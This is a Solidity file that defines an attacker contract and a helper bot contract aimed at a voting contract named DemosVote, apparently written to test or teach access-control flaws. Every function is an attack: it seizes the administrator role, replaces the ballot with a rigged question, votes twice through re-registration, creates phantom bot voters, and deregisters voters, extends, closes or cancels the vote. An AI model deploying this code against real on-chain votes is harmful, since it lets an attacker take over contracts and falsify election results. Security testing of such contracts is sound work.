// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IDemosVote {
    function creerScrutin(string memory, string[] memory, uint) external;
    function cloturerScrutin() external;
    function prolongerVote(uint) external;
    function inscrireElecteur(address) external;
    function desinscrireElecteur(address) external;
    function voter(uint) external;
    function modifierAdministrateur(address) external;
    function annulerScrutin() external;
}

contract Bot {
    IDemosVote public cible;
    constructor(IDemosVote c) { cible = c; }
    function voter(uint o) external { cible.voter(o); }
}

contract DemosVote_Attaquant {
    IDemosVote public cible;
    constructor(address c) { cible = IDemosVote(c); }

    function attaqueAdmin() external {
        cible.modifierAdministrateur(address(this));
    }

    function attaqueEcraser() external {
        string[] memory o = new string[](2);
        o[0] = "A";
        o[1] = "B";
        cible.creerScrutin("Question truquee", o, 1);
    }

    function attaqueDoubleVote(uint o) external {
        cible.inscrireElecteur(address(this));
        cible.voter(o);
        cible.inscrireElecteur(address(this)); 
        cible.voter(o);
    }

    function attaqueFantomes(uint o, uint n) external {
        for (uint i = 0; i < n; i++) {
            Bot b = new Bot(IDemosVote(address(cible)));
            cible.inscrireElecteur(address(b));
            b.voter(o);
        }
    }

    function attaqueDesinscrire(address v) external {
        cible.desinscrireElecteur(v);
    }

    function attaqueProlonger() external {
        cible.prolongerVote(100000);
    }

    function attaqueCloture() external {
        cible.cloturerScrutin();
    }

    function attaqueAnnuler() external {
        cible.annulerScrutin();
    }
}
